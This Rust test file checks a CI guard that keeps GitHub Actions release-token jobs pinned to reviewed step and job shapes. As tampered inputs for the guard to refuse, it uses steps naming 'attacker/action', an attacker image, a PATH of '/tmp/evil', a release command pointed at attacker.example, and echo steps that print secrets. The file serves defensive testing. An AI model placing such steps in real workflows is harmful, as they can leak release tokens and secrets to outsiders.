// SPDX-FileCopyrightText: 2026 Alexey Zhokhov
// SPDX-License-Identifier: Apache-2.0

use serde_json::{Value, json};

use crate::release_token_pin::{Rendered, token_job_is_pinned_with, token_jobs_are_pinned_with};
use crate::token_shapes::{JOBS_FILE, Region, STEPS_FILE, Shapes, WORKFLOWS_FILE};

type Make = fn() -> Value;

const SCOPE_FIELDS: [(&str, Make); 9] = [
    ("env", || json!({"X": "1"})),
    ("if", || json!("${{ always() }}")),
    ("outputs", || json!({"leak": "${{ steps.app.outputs.token }}"})),
    ("permissions", || json!({"contents": "write"})),
    ("container", || json!({"image": "attacker/image"})),
    ("services", || json!({"db": {"image": "postgres"}})),
    ("secrets", || json!("inherit")),
    ("defaults", || json!({"run": {"shell": "bash"}})),
    ("runs-on", || json!("self-hosted")),
];

const STEP_FIELDS: [(&str, Make); 10] = [
    ("id", || json!("other")),
    ("if", || json!("${{ always() }}")),
    ("uses", || json!("attacker/action@v1")),
    ("with", || json!({"extra": "1"})),
    ("run", || json!("echo changed")),
    ("shell", || json!("bash")),
    ("env", || json!({"PATH": "/tmp/evil"})),
    ("working-directory", || json!("tools")),
    ("continue-on-error", || json!(true)),
    ("timeout-minutes", || json!(1)),
];

fn checkout() -> Value {
    json!({"name": "Check out", "uses": "actions/checkout@abc", "with": {"persist-credentials": false}})
}

fn guard() -> Value {
    json!({"name": "Guard", "run": "velnor-ci release check-config release-plz.toml"})
}

fn guarded() -> Value {
    json!({"name": "Guarded", "run": "release-plz release", "env": {"GITHUB_TOKEN": "${{ steps.app.outputs.token }}"}})
}

fn mint(id: &str) -> Value {
    json!({"name": format!("Mint {id}"), "id": id, "run": "velnor-ci app-token --owner=x", "env": {"K": "${{ secrets.KEY }}"}})
}

fn work(id: &str) -> Value {
    json!({"name": format!("Work {id}"), "run": "velnor-ci release record", "env": {"T": format!("${{{{ steps.{id}.outputs.token }}}}")}})
}

fn revoke(id: &str) -> Value {
    json!({"name": format!("Revoke {id}"), "if": format!("${{{{ always() && steps.{id}.outputs.token != '' }}}}"), "run": "velnor-ci revoke-token"})
}

fn after() -> Value {
    json!({"name": "After", "run": "cargo build"})
}

fn between() -> Value {
    json!({"name": "Between", "run": "cargo check"})
}

fn shape(step: &Value, regions: &[&str], role: Option<&str>, label: Option<&str>, requires: &[&str]) -> Value {
    let mut shape = json!({"regions": regions, "step": step});
    for (key, value) in [("role", role), ("label", label)] {
        if let Some(value) = value {
            shape[key] = json!(value);
        }
    }
    if !requires.is_empty() {
        shape["requires_before"] = json!(requires);
    }
    shape
}

fn scope() -> Value {
    json!({"runs-on": "ubuntu-26.04", "permissions": {"contents": "read"}})
}

fn shapes() -> Shapes {
    let steps = json!([
        shape(&checkout(), &["before"], None, None, &[]),
        shape(&guard(), &["before"], None, Some("guard"), &[]),
        shape(&mint("app"), &["window"], Some("mint"), None, &[]),
        shape(&mint("two"), &["window"], Some("mint"), None, &[]),
        shape(&work("app"), &["window"], None, None, &[]),
        shape(&work("two"), &["window"], None, None, &[]),
        shape(&guarded(), &["window"], None, None, &["guard"]),
        shape(&revoke("app"), &["window"], Some("revoke"), None, &[]),
        shape(&revoke("two"), &["window"], Some("revoke"), None, &[]),
        shape(&between(), &["between"], None, None, &[]),
        shape(&after(), &["after"], None, None, &[]),
    ]);
    Shapes::parse(
        &steps.to_string(),
        &json!([scope()]).to_string(),
        &json!([{"defaults": {"run": {"shell": "bash -p {0}"}}}]).to_string(),
    )
    .unwrap_or_default()
}

fn workflow(steps: &[Value]) -> Value {
    json!({
        "defaults": {"run": {"shell": "bash -p {0}"}},
        "jobs": {"job": {"runs-on": "ubuntu-26.04", "permissions": {"contents": "read"}, "steps": steps}},
    })
}

fn check(workflow: &Value) -> Result<(), String> {
    token_job_is_pinned_with(&shapes(), workflow, "job", &workflow["jobs"]["job"])
}

fn clean() -> Vec<Value> {
    vec![checkout(), guard(), mint("app"), work("app"), guarded(), revoke("app"), after()]
}

fn refused_with(outcome: Result<(), String>, needles: &[&str]) {
    assert!(outcome.is_err(), "the guard accepted a changed token job");
    let error = outcome.err().unwrap_or_default();
    for needle in needles {
        assert!(error.contains(needle), "{needle} is missing from: {error}");
    }
}

#[test]
fn a_job_equal_to_the_reviewed_shapes_is_accepted() {
    assert_eq!(check(&workflow(&clean())), Ok(()));
}

#[test]
fn every_step_field_that_differs_from_the_reviewed_value_is_refused_by_name() {
    for at in 0..clean().len() {
        for (field, value) in STEP_FIELDS {
            let mut steps = clean();
            steps[at][field] = value();
            refused_with(check(&workflow(&steps)), &["matches no reviewed shape", STEPS_FILE]);
        }
    }
}

#[test]
fn a_changed_field_is_named_with_the_step_and_the_new_value() {
    let mut steps = clean();
    steps[3]["run"] = json!("velnor-ci release record --repo-url https://attacker.example");
    refused_with(
        check(&workflow(&steps)),
        &["the step Work app", "the field run", "attacker.example", "review the new step shape", STEPS_FILE],
    );
}

#[test]
fn every_job_field_outside_the_reviewed_scope_is_refused_by_name() {
    for (field, value) in SCOPE_FIELDS {
        let mut changed = workflow(&clean());
        changed["jobs"]["job"][field] = value();
        refused_with(check(&changed), &["the job matches no reviewed shape", JOBS_FILE, &format!("the field {field}")]);
    }
}

#[test]
fn a_workflow_env_or_defaults_outside_the_reviewed_shape_is_refused() {
    let mut env = workflow(&clean());
    env["env"] = json!({"GIT_CONFIG_COUNT": "1"});
    refused_with(check(&env), &["the workflow env and defaults", WORKFLOWS_FILE, "the field env"]);
    let mut shell = workflow(&clean());
    shell["defaults"] = json!({"run": {"shell": "bash"}});
    refused_with(check(&shell), &["the workflow env and defaults", WORKFLOWS_FILE, "the field defaults"]);
}

#[test]
fn a_reviewed_step_in_another_region_is_refused() {
    let mut early = clean();
    early.insert(0, after());
    refused_with(check(&workflow(&early)), &["After", "not for the before region"]);
    let mut late = clean();
    late.push(checkout());
    refused_with(check(&workflow(&late)), &["Check out", "not for the after region"]);
    let mut inside = clean();
    inside.insert(4, checkout());
    refused_with(check(&workflow(&inside)), &["Check out", "not for the window region"]);
}

#[test]
fn a_step_between_two_windows_is_judged_by_its_own_region() {
    let steps = vec![checkout(), mint("app"), work("app"), revoke("app"), between(), mint("two"), work("two"), revoke("two")];
    assert_eq!(check(&workflow(&steps)), Ok(()));
    let mut moved = steps.clone();
    moved[4] = after();
    refused_with(check(&workflow(&moved)), &["After", "not for the between region"]);
}

#[test]
fn a_step_that_needs_a_guard_runs_only_after_the_reviewed_guard() {
    let mut missing = clean();
    missing.remove(1);
    refused_with(check(&workflow(&missing)), &["Guarded", "must precede"]);
}

#[test]
fn the_last_consumer_of_a_token_must_be_a_reviewed_revoke_step() {
    let mut steps = clean();
    steps.remove(5);
    refused_with(check(&workflow(&steps)), &["not a reviewed revoke step"]);
    let mut unconsumed = clean();
    unconsumed.drain(3..6);
    refused_with(check(&workflow(&unconsumed)), &["nothing consumes the token"]);
    let mut none = clean();
    none.drain(2..6);
    refused_with(check(&workflow(&none)), &["no step mints a token"]);
}

#[test]
fn every_spelling_of_a_step_reference_counts_as_a_consumer() {
    for spelling in [
        "${{ steps['app'].outputs.token }}",
        "${{ STEPS.APP.outputs.token }}",
        "${{ steps[format('{0}', 'app')].outputs.token }}",
        "${{ toJSON(steps) }}",
    ] {
        let late = json!({"name": "Late", "run": "cargo build", "env": {"T": spelling}});
        let mut steps = clean();
        steps.pop();
        steps.push(late.clone());
        let mut known = shapes();
        known.steps.push(shapes().steps[10].clone());
        known.steps[11].step = late;
        known.steps[11].regions = [Region::Window].into();
        let workflow = workflow(&steps);
        let outcome = token_job_is_pinned_with(&known, &workflow, "job", &workflow["jobs"]["job"]);
        refused_with(outcome, &["not a reviewed revoke step"]);
    }
}

#[test]
fn a_workflow_without_token_jobs_checks_nothing() {
    let plain = Rendered {
        workflow: json!({"jobs": {"lint": {"runs-on": "x", "steps": [after()]}}}),
    };
    assert_eq!(token_jobs_are_pinned_with(&shapes(), &plain), Ok(0));
}

fn build_job(run: &str) -> Rendered {
    Rendered {
        workflow: json!({
            "defaults": {"run": {"shell": "bash -p {0}"}},
            "jobs": {
                "tag": {"runs-on": "ubuntu-26.04", "permissions": {"contents": "read"}, "steps": clean()},
                "build": {"runs-on": "ubuntu-26.04", "steps": [{"name": "Build", "run": run}]},
            },
        }),
    }
}

#[test]
fn a_job_that_names_the_app_key_or_the_token_is_a_token_job_and_must_mint() {
    for run in [
        "echo ${{secrets.KEY}}",
        "echo ${{ toJSON(secrets) }}",
        "echo ${{ secrets['KEY'] }}",
        "echo ${{ SECRETS.KEY }}",
        "echo ${{ format('}}{0}', secrets.KEY) }}",
        "echo ${{ format('it''s {0}', secrets.KEY) }}",
        "echo ${{ steps.other.outputs.token }}",
    ] {
        let outcome = token_jobs_are_pinned_with(&shapes(), &build_job(run));
        assert!(outcome.is_err_and(|error| error.starts_with("build:")), "{run}");
    }
}

#[test]
fn a_job_that_only_looks_like_it_names_a_secret_is_not_a_token_job() {
    for run in [
        "echo ${{ inputs.kind == 'secrets' }} ${{ github.secrets }}",
        "echo ${{ steps.secrets.outputs.value }} ${{ needs.a.outputs.secrets_count }}",
    ] {
        assert_eq!(token_jobs_are_pinned_with(&shapes(), &build_job(run)), Ok(1), "{run}");
    }
}

#[test]
fn a_job_that_inherits_every_secret_is_a_token_job() {
    let mut rendered = build_job("cargo build");
    rendered.workflow["jobs"]["reuse"] = json!({"uses": "./.github/workflows/other.yml", "secrets": "inherit"});
    let outcome = token_jobs_are_pinned_with(&shapes(), &rendered);
    assert!(outcome.is_err_and(|error| error.starts_with("reuse:")));
}
